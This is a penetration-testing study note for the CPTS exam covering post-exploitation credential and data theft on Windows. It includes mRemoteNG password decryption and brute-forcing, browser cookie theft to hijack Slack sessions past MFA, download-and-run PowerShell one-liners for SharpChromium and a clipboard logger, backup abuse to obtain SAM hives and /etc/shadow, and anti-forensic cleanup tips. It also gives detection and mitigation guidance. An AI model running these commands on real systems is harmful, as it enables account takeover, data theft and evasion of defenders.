---
tags:
  - cpts
  - penetration-testing
  - pillaging

date: "{{DATE}}"
status: complete
difficulty: intermediate

---


---

`


# Pillaging: Post-Exploitation Data Extraction

> **🎯 Objective:** Systematically extract valuable information (credentials, configurations, sensitive data) from a compromised system to enable lateral movement, privilege escalation, or completion of assessment goals.

---

## 📋 Overview

**Pillaging** is the process of obtaining information from a compromised system. This data can include personal information, corporate blueprints, credit card data, server/infrastructure details, passwords, or any credentials relevant to the company or security assessment. 

Because this data is stored across various applications, services, and device types, you must know where to look and which specific tools to use to extract, decode, or read the targeted data. Knowledge of commonly used applications, server software, and middleware is essential, as they store data in various formats and locations.

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Identify Data Sources
Do not limit your search. Valuable information can be found in:
*   **Installed Applications & Services:** Websites, File Shares, Databases, Directory Services (AD, Azure AD), Name Servers, Deployment Services, Certificate Authorities, Source Code Management Servers, Virtualization, Messaging, Monitoring/Logging Systems, and **Backups**.
*   **Sensitive Data Collections:** Keylogging outputs, Screen Captures, Network Traffic Captures (PCAPs), Previous Audit reports.
*   **User Information:** History files, interesting documents (`.doc/x`, `.xls/x`, `password.*`, `pass.*`), Roles and Privileges, Web Browsers, and IM Clients.

### 2. Enumerate Installed Applications
Understanding installed apps reveals tools used to manage the environment (which often hold credentials).

**Quick Method (Directory Listing):**
```cmd
dir "C:\Program Files"
dir "C:\Program Files (x86)"
```
> [!SUCCESS] Look for: Remote management tools (mRemoteNG, TeamViewer), VPN clients (OpenVPN), or custom business software.

**Granular Method (PowerShell & Registry):**
Applications register themselves in the Windows Registry. Query this for exact names, versions, and install paths:
```powershell
# Query 64-bit applications
$INSTALLED = Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion, InstallLocation

# Query 32-bit applications on 64-bit OS
$INSTALLED += Get-ItemProperty HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion, InstallLocation

# Filter out nulls, sort uniquely, and format as a table
$INSTALLED | ?{ $_.DisplayName -ne $null } | sort-object -Property DisplayName -Unique | Format-Table -AutoSize
```

---

## 💥 Phase 2: Exploitation (Pillaging Vectors)

### Attack Vector 1: mRemoteNG Credential Extraction
**What it is:** A remote connection manager (RDP, VNC, SSH).  
**The Flaw:** It saves connection info and credentials in an XML file. If the user doesn't set a custom master password, it uses a **hardcoded master password: `mR3m`**.
*   **Default Location:** `%USERPROFILE%\APPDATA\Roaming\mRemoteNG\confCons.xml`

**Step 1: Locate and inspect the file**
```powershell
ls C:\Users\<USERNAME>\AppData\Roaming\mRemoteNG
type C:\Users\<USERNAME>\AppData\Roaming\mRemoteNG\confCons.xml
```
> [!INFO] XML Structure: The root `<Connections>` element has a `Protected` attribute (encrypted master password). `<Node>` elements contain `Username`, `Domain`, `Hostname`, and an encrypted `Password` attribute.

**Step 2: Decrypt the Password**
Use `mremoteng_decrypt.py` on your attack machine.
*   *Scenario A: No custom password (uses default `mR3m`)*
    ```bash
    python3 mremoteng_decrypt.py -s "sPp6b6Tr2iyXIdD/KFNGEWzzUyU84ytR95psoHZAFOcvc8LGklo+XlJ+n+KrpZXUTs2rgkml0V9u8NEBMcQ6UnuOdkerig=="
    # Output: Password: ASDki230kasd09fk233aDA
    ```
*   *Scenario B: Custom password is known*
    ```bash
    python3 mremoteng_decrypt.py -s "<encrypted_string>" -p admin
    ```
*   *Scenario C: Custom password is unknown (Brute-force)*  
    If you try to decrypt without the password, you get `ValueError: MAC check failed`. You can brute-force it using a bash for-loop targeting either the `Protected` attribute or the `Password` attribute directly:
    ```bash
    for password in $(cat /usr/share/wordlists/fasttrack.txt); do 
        echo $password
        python3 mremoteng_decrypt.py -s "<encrypted_string>" -p $password 2>/dev/null
    done
    ```

### Attack Vector 2: IM Client Cookie Theft (Slack/Teams)
IM clients hold private chats and credentials. If you cannot get plaintext credentials or bypass MFA, **steal the session cookie**. For Slack, the target authentication cookie is named `d`.

#### Method A: Firefox Cookie Extraction
Firefox saves cookies in an SQLite database.
1. **Copy the database:**
   ```powershell
   copy $env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite .
   ```
2. **Extract the specific cookie** (transfer `cookies.sqlite` to your attack machine):
   ```bash
   python3 cookieextractor.py --dbpath "/home/plaintext/cookies.sqlite" --host slack --cookie d
   ```
3. **Impersonation:** Install the "Cookie-Editor" browser extension. Navigate to `slack.com`, open the extension, paste the extracted `d` cookie value, save, and refresh. You are now logged in as the user.

#### Method B: Chromium-based (Chrome/Edge) Cookie Extraction
Chromium encrypts cookie values using the Windows **Data Protection API (DPAPI)**, tying encryption to the specific user/computer session.
1. **The Tool:** `Invoke-SharpChromium.ps1` (by S3cur3Th1sSh1t).
2. **The Path Issue:** Modern Chrome stores cookies in `...\Default\Network\Cookies`, but older versions of SharpChromium hardcode the path to `...\Default\Cookies`, causing a `Could not find file` error.
3. **The Fix:** Manually copy the file to the expected location *before* running the tool:
   ```powershell
   copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies" "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies"
   ```
4. **Execution:**
   ```powershell
   IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/S3cur3Th1sSh1t/PowerSharpPack/master/PowerSharpBinaries/Invoke-SharpChromium.ps1')
   Invoke-SharpChromium -Command "cookies slack.com"
   ```
   This outputs a JSON array containing the decrypted `d` cookie value, which you can then inject via Cookie-Editor exactly as you did with Firefox.

### Attack Vector 3: Clipboard Monitoring
Network admins often copy/paste passwords or 2FA soft tokens into RDP sessions, defeating traditional keyloggers.
*   **Tool:** `Invoke-Clipboard.ps1` (by InGuardians).
*   **Execution:**
  ```powershell
  IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/inguardians/Invoke-Clipboard/master/Invoke-Clipboard.ps1')
  Invoke-ClipboardLogger
  ```
> [!SUCCESS] The script runs in the background. When the user copies something, it prints it directly to your PowerShell session (e.g., a URL, username, and complex password).

### Attack Vector 4: Backup Server Abuse (`restic` example)
Backups are copies of data for disaster recovery. **Crucial detail:** Backup accounts usually require *local administrative privileges* on target machines to read all files. If you own the backup server, you own the data of every machine it backs up.

**Step 1: Initialize a Repository** (Requires a password, often set via environment variable)
```powershell
mkdir E:\restic2
restic.exe -r E:\restic2 init
# Prompts for password, or uses $env:RESTIC_PASSWORD if set
```

**Step 2: Create a Backup**
```powershell
$env:RESTIC_PASSWORD = 'Password'
restic.exe -r E:\restic2\ backup C:\SampleFolder
```

**Step 3: Backup Locked Files (VSS)**  
If backing up active OS files (like `C:\Windows`), use `--use-fs-snapshot` to create a Volume Shadow Copy. *(Note: You may still get `Access is denied` for specific files if your user lacks rights, but the snapshot will still be created).*
```powershell
restic.exe -r E:\restic2\ backup C:\Windows\System32\config --use-fs-snapshot
```

**Step 4: List Snapshots** (Find the backup ID you want to steal)
```powershell
restic.exe -r E:\restic2\ snapshots
```

**Step 5: Restore the Backup** (Extract data to a directory you control)
```powershell
restic.exe -r E:\restic2\ restore 9971e881 --target C:\Restore
```
> [!WARNING] Restored data mirrors the original absolute path. If you backed up `C:\SampleFolder`, it restores to `C:\Restore\C\SampleFolder`.

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

### What to Hunt For in Restored Backups
*   **Linux Backups:** `/etc/shadow` (for password cracking), web configuration files, `.ssh/` directories (for private SSH keys).
*   **Windows Backups:** `SAM` & `SYSTEM` registry hives (to extract local account password hashes), `web.config` files, and other hardcoded credential stores.

### Cleanup & Stealth
*   **Do not delete** the original backup repository; defenders rely on it. 
*   If you copied files to bypass tool pathing (like the Chrome `Cookies` file), delete your duplicate copy to avoid leaving anomalous files in `AppData`.
*   Clear your PowerShell history (`Clear-History`) after running extraction commands.
*   When searching IM clients or restored files, use targeted searches (e.g., "creds", "password", "api_key") rather than downloading entire databases, which triggers DLP (Data Loss Prevention) alerts.

---

## 🗺️ Exam Mental Model

```text
Pillaging Workflow
 ├── 1. Enumerate Apps      ➔ dir "Program Files" OR PowerShell Registry Query
 ├── 2. Hunt Credentials    ➔ mRemoteNG (confCons.xml) ➔ mremoteng_decrypt.py (-s / -p / brute-force)
 ├── 3. Bypass MFA          ➔ Steal Browser Cookies (Firefox: sqlite / Chrome: DPAPI + SharpChromium path fix) ➔ Inject via Cookie-Editor
 ├── 4. Capture Input       ➔ Invoke-ClipboardLogger (catches copy/pasted passwords/2FA)
 └── 5. Abuse Backups       ➔ restic (init ➔ backup w/ VSS ➔ snapshots ➔ restore) ➔ Hunt for SAM/SYSTEM or /etc/shadow
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs / EDR) | Mitigation |
|---|---|---|
| mRemoteNG Abuse | Unusual process execution (`python.exe` accessing `AppData`), network connections to decryption tools. | Enforce strong, unique master passwords. Migrate to enterprise Privileged Access Management (PAM) vaults. |
| Browser Cookie Theft | EDR alerts on `SharpChromium` or unauthorized access to `cookies.sqlite` / `Network\Cookies`. | Restrict user access to their own `AppData` directories. Enforce strict EDR rules on DPAPI decryption attempts. |
| Clipboard Monitoring | PowerShell script block logging (Event ID 4104) showing `Invoke-ClipboardLogger`. | Train admins to use password manager "auto-type" features instead of copy-pasting. Clear clipboard via Group Policy. |
| Backup Server Compromise | Unusual `restic.exe` execution, unexpected VSS creation, or large data reads from backup repositories. | Apply least privilege to backup service accounts. Encrypt backup repositories and manage passwords in a secure vault, not environment variables. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **mRemoteNG Default Password:** The hardcoded master password is `mR3m`. Always try this first before brute-forcing.
> 2. **Chromium Path Quirk:** Modern Chrome stores cookies in `...\Default\Network\Cookies`. Tools like `SharpChromium` may fail unless you manually copy the file to `...\Default\Cookies` first.
> 3. **Cookies Bypass MFA:** Stealing the `d` cookie for Slack (or equivalent tokens for Teams) completely bypasses Multi-Factor Authentication.
> 4. **Backups = Goldmine:** Backup accounts often have local admin rights everywhere. Restoring a backup can yield historical, unrotated credentials (like old `web.config` files or SAM hives).
> 5. **VSS for Locked Files:** Use `--use-fs-snapshot` in `restic` to bypass file locks on active OS directories, though access rights still apply.

---

## 🔗 Related Topics
- [[Windows Privilege Escalation Overview]]
- [[Credential Dumping (Mimikatz / LSASS)]]
- [[Data Protection API (DPAPI) Exploitation]]
- [[Lateral Movement via RDP/SSH]]

---

## 🧪 Practice
- [ ] **HTB Machine Practice:** Identify a machine featuring `mRemoteNG` (e.g., machines with "Remote" or "Management" in the name) and manually decrypt the `confCons.xml` file.
- [ ] **Cookie Theft Drill:** On a controlled Windows VM, install Chrome, log into a test web app, and practice using `Invoke-SharpChromium` (including the file copy path fix) to extract and reuse the session cookie.
- [ ] **Backup Abuse Drill:** Download `restic` on a Windows VM. Initialize a repo, back up a folder containing a fake `web.config` with a password, and practice restoring it to a new directory to retrieve the credential.
```

### Why This Format Works for Your HTB Studies:
1. **Zero Detail Loss:** Every single command, flag (`-s`, `-p`, `--use-fs-snapshot`), and file path from the lecture is explicitly written out and explained.
2. **Actionable Structure:** The "Phase" breakdown mirrors exactly how you will operate during an HTB machine or CPTS exam: Enumerate ➔ Exploit specific vectors ➔ Post-Exploit/Cleanup.
3. **Clarity on Complex Topics:** The Chromium DPAPI path issue and the mRemoteNG brute-forcing loop are broken down into "The Flaw," "The Fix," and "The Execution" so you understand *why* you are running the command, not just copying it.